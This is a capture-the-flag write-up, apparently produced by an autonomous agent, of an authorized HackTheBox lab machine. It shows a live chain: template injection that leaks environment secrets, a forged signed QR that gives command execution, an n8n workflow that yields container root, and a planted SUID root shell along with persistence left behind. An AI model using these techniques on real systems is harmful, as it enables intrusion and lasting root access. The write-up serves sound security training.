<!--
Source: solved live by ARTEX (autonomous agent) 2026-12-27, authorized HackTheBox
lab machine (Season 12 Aero, hard Linux). Evidence: reports/htb-takeoff-10.129.10.96-2026-12-27/
(full REPORT.md sections 0-11 with verbatim PoCs, findings #16-#30, AGENT-TRACE.md).
Machine: HTB Takeoff — HTB Airways booking app (Go/Echo). Flags rotate per instance.
-->
# Takeoff — HTB hard Linux (10.129.10.96), solved 2026-12-27

## Chain

1. **Recon**: 22/ssh locked + 80/http (nginx → Go Echo app, `X-Powered-By: Echo`).
   Host `takeoff.htb`. Register, book a flight — the booking flow produces a
   **ticket PDF with a QR boarding pass** and a user-editable **notes** field.
2. **SSTI in the ticket notes**: notes render through Go `text/template` when
   the PDF is downloaded; the context exposes `.File` →
   `{{.File "/proc/self/environ"}}` leaks **`TICKET_VALIDATION_TOKEN`** and
   **`N8N_API_KEY`** (also leaks on the HTML preview path).
3. **Forged QR → www-data**: the QR = gob stream + HMAC-SHA256; fields include
   `NotifyCmd`, executed by the **unauthenticated** `POST /api/check-in`.
   Byte-surgery the gob (same-length NotifyCmd swap, fix length prefixes),
   re-sign with the leaked token, submit → **RCE as www-data**.
4. **n8n container root**: n8n on 127.0.0.1:5678 trusts the leaked public-api
   JWT; create an **Execute Command** workflow → **uid 0 in the container**.
   Its `/root` = rw bind of host `/home/kpark` → **user flag** readable.
5. **Host root**: through the mount plant an SSH key in `/home/kpark/.ssh/`
   and a copy of `/bin/bash` made `root:root 4755`; SSH as kpark →
   `/home/kpark/sb -p` → `euid=0(root)` → **root flag**.

## Commands (executed live during the ARTEX run)

```bash
# 1. recon + booking
nmap -p1-1024 -T4 -n -Pn --open 10.129.10.96        # 22, 80
curl -s http://10.129.10.96/ | grep -i echo         # Go Echo app
# register testpass@… , signin → session_token (HS256 JWT)

# 2. SSTI in ticket notes (the entry point)
# book a flight, set notes = {{.File "/proc/self/environ"}} before generating the ticket
curl -s -b "session_token=…" http://10.129.10.96/tickets/<REF>/pdf -o ticket.pdf
pdftotext ticket.pdf - | grep -E 'TICKET_VALIDATION_TOKEN|N8N_API_KEY'
# → TICKET_VALIDATION_TOKEN=…  N8N_API_KEY=eyJhbGci…

# 3. forged QR
# decode the fresh booking's QR gob (base64 → gob stream), find NotifyCmd string
python3 forge.py   # byte-surgery: same-length NotifyCmd swap inside interior JSON
                  # re-sign: hmac.new(key=TICKET_VALIDATION_TOKEN, msg=gob, sha256)
curl -s -X POST http://10.129.10.96/api/check-in --data-urlencode qr_data=<forged>
# → NotifyCmd executes as www-data (sandbox constraint: in-band output channel,
#   e.g. write result to /tmp/uf.txt then read via a fresh SSTI ticket .File)

# 4. n8n container root
curl -s -H "Authorization: Bearer eyJhbGci…" http://127.0.0.1:5678/api/v1/workflows -d '{…Execute Command node…}'
# → uid 0 in container; /root = /home/kpark (rw) → cat /home/kpark/user.txt  === user flag

# 5. host root via bind mount
ssh -i k841_ed25519 kpark@10.129.250.248 'cp /bin/bash /home/kpark/pb && chmod 755 /home/kpark/pb'
# container root: cp /root/pb /root/sb && chmod 4755 /root/sb   (host /home/kpark/sb root:root 4755)
ssh kpark@10.129.250.248 '/home/kpark/sb -p -c "id; cat /root/root.txt"'
# uid=1001(kpark) … euid=0(root)  === root flag
```

## Privesc insight

Two trust boundaries in one: a root container whose **home mount is the host
user's home** (write-through = host persistence + SUID planting) and a
signed-QR command field executed **unauthenticated**. The SSTI is the key to
both secrets, but each stage is independently exploitable.

## ARTEX run notes (post-mortem)

- First instance (10.129.250.248): **~10 h wasted before the SSTI was found** —
  the run brute-forced JWT/HMAC secrets and QR fields instead of mapping
  *which user-controlled field reaches which server-side renderer*. The notes
  field → PDF render path was the gap; the walkthrough-research steer (public
  writeups for the Aero season box) corrected it in one directive. Lesson
  recorded in the methodology: input-field × renderer inventory before any
  brute.
- Instance restarts invalidate flags: both flags were captured minutes before
  HTB stopped the instance; the re-IP run (10.129.10.96) re-proved the whole
  chain in ~2 h from staged scripts.
- Sandbox constraint: no inbound callbacks — reverse shells replaced by
  in-band output channels (SSTI `.File` readback, webhook stdout reads).
- Persistence left per operator directive (hint #795): `/home/kpark/sb`
  (root:root 4755) + authorized_keys with the audit key + n8n workflow active.
